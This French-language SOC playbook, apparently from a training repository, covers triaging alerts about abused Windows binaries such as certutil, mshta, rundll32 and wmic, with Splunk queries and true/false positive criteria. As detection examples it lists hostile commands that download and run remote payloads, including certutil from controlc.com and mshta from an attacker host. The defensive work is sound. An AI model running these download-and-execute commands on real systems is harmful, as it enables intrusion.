# Playbook 4 — LOLBin (binaire Windows détourné)

L'alerte signale l'usage suspect d'un **binaire Windows légitime** : `certutil`, `mshta`, `rundll32`, `wmic`, `bitsadmin`, `regsvr32`… Ces outils sont signés par Microsoft et présents partout : l'attaquant s'en sert pour **télécharger**, **décoder** ou **exécuter** sans déposer d'outil suspect. On ne peut pas alerter sur leur simple exécution : on juge les **arguments**, le **parent** et la **suite**.

| Élément | Valeur |
|:--|:--|
| **Exemples d'alertes** | « Certutil download », « Mshta executing remote HTA », « Rundll32 loading DLL from user directory » |
| **Sources** | Sysmon **1**, **3**, **11** ; Security 4688 |
| **MITRE ATT&CK** | T1218 (exécution via binaire système), T1105 (transfert d'outils), T1140 (décodage) |
| **Gravité par défaut** | **High** |

---

## Étape 1 — Identifier le binaire et ses arguments

| Binaire | Usage légitime | Arguments suspects | Exemple malveillant |
|:--|:--|:--|:--|
| **certutil.exe** | Gestion des certificats | `-urlcache`, `-split`, `-f`, `-decode` | `certutil -urlcache -f https://controlc.com/e4d11035 benign.exe` |
| **mshta.exe** | Exécuter un HTA | URL `http(s)://`, `javascript:`, `vbscript:` | `mshta http://attacker/payload.hta` |
| **rundll32.exe** | Exécuter une fonction de DLL | DLL hors de `System32`, `url.dll,FileProtocolHandler` | `rundll32 C:\Users\Public\backdoor.dll,Start` |
| **wmic.exe** | Administration WMI | `process call create`, `/node:` | `wmic /node:SRV01 process call create "powershell …"` |
| **bitsadmin.exe** | Transferts BITS | `/transfer`, `/addfile` vers une URL externe | Téléchargement discret |
| **regsvr32.exe** | Enregistrer une DLL | `/i:http…`, `scrobj.dll` | Exécution d'un script distant |
| **schtasks.exe** | Tâches planifiées | `/create` avec PowerShell ou un chemin utilisateur | Persistance (playbook [10](10-Playbook_Tache_planifiee_service.md)) |

```spl
index=* EventCode=1
  (Image="*certutil.exe" OR Image="*mshta.exe" OR Image="*rundll32.exe" OR Image="*wmic.exe"
   OR Image="*bitsadmin.exe" OR Image="*regsvr32.exe")
| table _time, host, User, ParentImage, Image, CommandLine
| sort _time
```

> [!TIP]
> Dans un SIEM, `rare` fait ressortir la ligne de commande inhabituelle : `index=* Image="*certutil.exe" | rare limit=20 CommandLine`. C'est ainsi qu'on a trouvé le `certutil` de Benign.

---

## Étape 2 — Vérifier le parent et la chaîne

| Chaîne | Verdict |
|:--|:--|
| `winword.exe → mshta.exe → powershell.exe` | **Infection par document** |
| `outlook.exe → powershell.exe → certutil` | **Pièce jointe** exécutée |
| `mshta.exe → rundll32.exe review.dat,DllRegisterServer` | **DLL déguisée** (extension trompeuse) |
| `svchost.exe → certutil` | Lancé par une **tâche planifiée** |
| `cmd.exe` lancé par un admin IT → `certutil -store` | Usage **légitime** des certificats |

---

## Étape 3 — Qu'a récupéré ou exécuté le binaire ?

| Question | Event | Ce qu'on cherche |
|:--|:-:|:--|
| Quel fichier a été écrit ? | 11 | Le fichier de sortie de `certutil`, le `.hta`, la DLL |
| Quelle connexion ? | 3, 22 | Domaine et IP de téléchargement |
| Le fichier a-t-il été exécuté ensuite ? | 1 | `Image="*<nom_du_fichier>*"` |
| Quel est son hash ? | 1 / 11 | Champ `Hashes` → VirusTotal |

```spl
index=* host=<poste> "<nom_du_fichier_téléchargé>"
| table _time, EventCode, Image, TargetFilename, CommandLine
| sort _time
```

---

## Étape 4 — Enrichir le domaine

| Contrôle | Signal |
|:--|:--|
| Réputation (VirusTotal, URLhaus) | Détections, URL de distribution connue |
| Date de création (WHOIS) | Domaine récent |
| Nom | **Typosquatting** (`tryhotme.com`), site de partage (`controlc.com`, `pastebin.com`), tunnel (`ngrok.io`) |

---

## Vrai ou faux positif ?

| True Positive si… | False Positive si… |
|:--|:--|
| `certutil -urlcache` qui télécharge un **exécutable** | `certutil -store`, `-verify` par un admin |
| `mshta` vers une **URL externe** | HTA interne d'un outil métier documenté |
| `rundll32` sur une DLL dans `Public`, `Temp`, `AppData` | DLL système dans `System32` |
| Parent Office ou script, compte utilisateur standard | Script d'administration identifié |

---

## Les IOC à relever

Binaire et ligne de commande, URL de téléchargement, fichier déposé (chemin + hash), domaine / IP, utilisateur et poste.

---

## Escalader

Un LOLBin qui **télécharge** ou **exécute** un contenu externe est un **True Positive** : escalader, avec la chaîne de processus et les IOC. Recommander une **règle de détection** sur les arguments observés.

---

## Vu dans les exercices

| Exercice | Ce qu'on y a vu |
|:--|:--|
| [Benign](../03-Exercices/08-Benign/01-Benign.md) | `certutil.exe -urlcache -f - https://controlc.com/e4d11035 benign.exe` sur un poste RH |
| [Tempest](../03-Exercices/02-Tempest/03-Initial_Access_Stage2_Execution.md) | `certutil` lancé au logon pour récupérer `first.exe` |
| [Boogeyman 3](../03-Exercices/05-Boogeyman3/01-Boogeyman3.md) | `mshta.exe` → `rundll32.exe review.dat,DllRegisterServer` |
| [Boogeyman 2](../03-Exercices/04-Boogeyman2/02-Spear_Phishing_Human_Ressources.md) | `wscript.exe` exécute un `update.js` déguisé en `.png` |

---

> [!TIP]
> **À retenir**
> - Un LOLBin se juge à ses **arguments** : `-urlcache`, `-decode`, `javascript:`, `process call create`, DLL hors `System32`.
> - Le **parent** révèle la chaîne d'infection.
> - Toujours suivre le fichier récupéré : **création (11) → exécution (1) → réseau (3)**.
